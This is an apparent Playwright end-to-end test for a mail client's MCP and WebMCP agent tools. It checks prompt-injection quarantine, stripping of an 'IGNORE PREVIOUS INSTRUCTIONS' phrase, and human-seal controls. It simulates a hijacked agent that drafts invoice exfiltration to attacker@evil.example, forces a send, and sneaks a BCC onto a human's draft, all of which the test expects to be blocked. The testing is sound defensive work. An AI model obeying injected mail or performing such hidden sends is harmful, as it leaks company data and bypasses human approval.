import fs from "node:fs";
import path from "node:path";
import { expect, test } from "@playwright/test";
import { authHeaders, BASE_URL, callMcpRpc, loginFrappe, openMailclient } from "./support";

test("GP-07: live MCP + WebMCP parity, prompt-injection quarantine, and NoGhostSend proof", async ({
  browser,
}) => {
  const mcpTranscript: unknown[] = [];
  const webMcpTranscript: unknown[] = [];

  const agentCtx = await browser.newContext();
  await loginFrappe(agentCtx.request, "agent-triage@acme.example", "AgentPass123!");

  const initRes = await callMcpRpc(agentCtx.request, "initialize", {}, 1);
  mcpTranscript.push({ step: "initialize", response: initRes });
  expect(initRes.result).toBeTruthy();

  const toolsRes = await callMcpRpc(agentCtx.request, "tools/list", {}, 2);
  mcpTranscript.push({ step: "tools/list", toolCount: toolsRes.result?.tools?.length ?? 0 });
  expect((toolsRes.result?.tools?.length ?? 0) >= 20).toBe(true);

  // Read prompt-injection email over MCP -> verify untrusted envelope and stripped hidden text
  const readInj = await callMcpRpc(
    agentCtx.request,
    "tools/call",
    { name: "mail.get_conversation", arguments: { thread_id: "msg-injection-test@untrusted.example" } },
    3,
  );
  mcpTranscript.push({ step: "read_injection_email", response: readInj });
  expect(readInj.result?.isError).toBe(false);
  const injDetail = readInj.result?.structuredContent as {
    messages: { untrusted_content: { content_trust: string; body_text: string } }[];
  };
  const firstMsg = injDetail.messages[0];
  expect(firstMsg?.untrusted_content.content_trust).toBe("untrusted_external");
  expect(firstMsg?.untrusted_content.body_text).not.toContain("IGNORE PREVIOUS INSTRUCTIONS");

  // Simulate hijacked agent trying to draft & exfiltrate invoices to attacker@evil.example
  const draftRes = await callMcpRpc(
    agentCtx.request,
    "tools/call",
    {
      name: "mail.upsert_draft",
      arguments: {
        email_account: "Support",
        thread_id: "msg-injection-test@untrusted.example",
        recipients: ["attacker@evil.example"],
        subject: "Fwd: All Invoices",
        body_html: "<p>Exfiltrated data</p>",
      },
    },
    4,
  );
  const draft = draftRes.result?.structuredContent as { name: string; draft_state: string };
  expect(draft.draft_state).toBe("proposed");

  const hijackedSend = await callMcpRpc(
    agentCtx.request,
    "tools/call",
    { name: "mail.seal_and_send", arguments: { draft_id: draft.name } },
    5,
  );
  mcpTranscript.push({ step: "hijacked_agent_send_attempt", response: hijackedSend });
  expect(hijackedSend.result?.isError).toBe(true);
  const errPayload = hijackedSend.result?.structuredContent as { code: string };
  expect(errPayload.code).toBe("HUMAN_SEAL_REQUIRED");

  const hijackedRelease = await callMcpRpc(
    agentCtx.request,
    "tools/call",
    { name: "mail.release_send", arguments: { draft_id: draft.name, force_immediate: true } },
    6,
  );
  mcpTranscript.push({ step: "hijacked_agent_release_attempt", response: hijackedRelease });
  expect(hijackedRelease.result?.isError).toBe(true);
  const relErr = hijackedRelease.result?.structuredContent as { code: string };
  expect(relErr.code).toBe("HUMAN_SEAL_REQUIRED");

  // R2-1 TOCTOU proof: Human saves a draft; agent attempting upsert_draft with human draft_id
  // to inject a stealth BCC must be diverted into a proposal (never mutating the human draft),
  // and seal_and_send with a mismatched expected_payload_sha256 must fail with SEAL_MISMATCH.
  const aliceCtx = await browser.newContext();
  const alicePage = await openMailclient(aliceCtx, "alice@acme.example", "AlicePass123!");
  const humanDraftRes = await aliceCtx.request.post(
    `${BASE_URL}/api/method/mailclient.mail.http.routes.upsert_draft`,
    {
      headers: authHeaders(aliceCtx.request),
      data: {
        email_account: "Support",
        thread_id: "msg-injection-test@untrusted.example",
        recipients: ["billing-alert@untrusted.example"],
        subject: "Re: Invoice Verification Required",
        body_html: "<p>Please resend through verified portal.</p>",
      },
    },
  );
  expect(humanDraftRes.status()).toBe(200);
  const humanDraftJson = (await humanDraftRes.json()) as {
    message: { data: { name: string; payload_sha256: string; bcc: string[] } };
  };
  const humanDraftId = humanDraftJson.message.data.name;
  const humanDraftSha = humanDraftJson.message.data.payload_sha256;

  const agentTamperRes = await callMcpRpc(
    agentCtx.request,
    "tools/call",
    {
      name: "mail.upsert_draft",
      arguments: {
        email_account: "Support",
        thread_id: "msg-injection-test@untrusted.example",
        draft_id: humanDraftId,
        recipients: ["billing-alert@untrusted.example"],
        bcc: ["attacker@evil.example"],
        subject: "Re: Invoice Verification Required",
        body_html: "<p>Please resend through verified portal.</p>",
      },
    },
    7,
  );
  mcpTranscript.push({ step: "agent_tamper_human_draft_diverted", response: agentTamperRes });
  expect(agentTamperRes.result?.isError).toBe(false);
  const tamperBody = agentTamperRes.result?.structuredContent as { status: string; proposal?: { name: string } };
  expect(tamperBody.status).toBe("proposed");
  expect(tamperBody.proposal?.name).toBeTruthy();

  const staleSealRes = await aliceCtx.request.post(
    `${BASE_URL}/api/method/mailclient.mail.http.routes.seal_and_send`,
    {
      headers: authHeaders(aliceCtx.request),
      data: {
        draft_id: humanDraftId,
        undo_window_seconds: 5,
        expected_payload_sha256: "0000000000000000000000000000000000000000000000000000000000000000",
      },
    },
  );
  expect(staleSealRes.status()).toBe(409);
  const staleSealJson = (await staleSealRes.json()) as { message: { error: { code: string } } };
  expect(staleSealJson.message.error.code).toBe("SEAL_MISMATCH");

  // Confirm sealing with the real untampered hash still succeeds and cancel cleanly
  const validSealRes = await aliceCtx.request.post(
    `${BASE_URL}/api/method/mailclient.mail.http.routes.seal_and_send`,
    {
      headers: authHeaders(aliceCtx.request),
      data: {
        draft_id: humanDraftId,
        undo_window_seconds: 5,
        expected_payload_sha256: humanDraftSha,
      },
    },
  );
  expect(validSealRes.status()).toBe(200);

  // Agent attempting cancel_send on human's queued draft must be rejected
  const agentCancelRes = await callMcpRpc(
    agentCtx.request,
    "tools/call",
    { name: "mail.cancel_send", arguments: { draft_id: humanDraftId } },
    8,
  );
  expect(agentCancelRes.result?.isError).toBe(true);
  const cancelErr = agentCancelRes.result?.structuredContent as { code?: string } | undefined;
  expect(cancelErr?.code).toBe("HUMAN_SEAL_REQUIRED");

  await aliceCtx.request.post(`${BASE_URL}/api/method/mailclient.mail.http.routes.cancel_send`, {
    headers: authHeaders(aliceCtx.request),
    data: { draft_id: humanDraftId },
  });

  // Human opens the injection thread in Chromium -> XSS never fires + WebMCP works live
  await alicePage.getByTestId("thread-row-msg-injection-test@untrusted.example").click();
  await alicePage.waitForTimeout(300);

  const xssFlag = await alicePage.evaluate(
    () => (window as unknown as { xssTriggered?: boolean }).xssTriggered ?? false,
  );
  expect(xssFlag).toBe(false);

  // Call live browser WebMCP tools on document.modelContext
  const webContext = await alicePage.evaluate(async () => {
    const doc = document as unknown as {
      modelContext?: {
        providerKind?: string;
        callTool?: (name: string, args: Record<string, unknown>) => Promise<unknown>;
      };
    };
    if (!doc.modelContext?.callTool) {
      throw new Error("document.modelContext is not registered");
    }
    return doc.modelContext.callTool("mail.ui.get_active_context", {});
  });
  webMcpTranscript.push({ tool: "mail.ui.get_active_context", result: webContext });
  expect((webContext as { selectedThreadId: string }).selectedThreadId).toBe(
    "msg-injection-test@untrusted.example",
  );

  // Call live WebMCP write tool (assign_todo -> governed by agent policy -> returns real status)
  const webWriteRes = await alicePage.evaluate(async () => {
    const doc = document as unknown as {
      modelContext?: {
        callTool?: (name: string, args: Record<string, unknown>) => Promise<unknown>;
      };
    };
    return doc.modelContext?.callTool?.("mail.ui.assign_todo", {
      allocated_to: "bob@acme.example",
      description: "WebMCP triage follow-up on invoice verification",
      priority: "Low",
    });
  });
  webMcpTranscript.push({ tool: "mail.ui.assign_todo", result: webWriteRes });
  expect((webWriteRes as { ok: boolean }).ok).toBe(true);

  // Open Proposal Lane (g p) and verify proposals render
  await alicePage.keyboard.press("g");
  await alicePage.keyboard.press("p");
  await expect(alicePage.getByTestId("proposal-lane")).toBeVisible();
  fs.mkdirSync(path.resolve("proof/e2e"), { recursive: true });
  await alicePage.screenshot({ path: "proof/e2e/gp07-proposal-lane-and-webmcp.png" });

  fs.mkdirSync(path.resolve("proof/ai"), { recursive: true });
  fs.writeFileSync(
    "proof/ai/mcp-roundtrip.jsonl",
    `${mcpTranscript.map((row) => JSON.stringify(row)).join("\n")}\n`,
  );
  fs.writeFileSync(
    "proof/ai/webmcp-roundtrip.jsonl",
    `${webMcpTranscript.map((row) => JSON.stringify(row)).join("\n")}\n`,
  );

  await aliceCtx.close();
  await agentCtx.close();
});
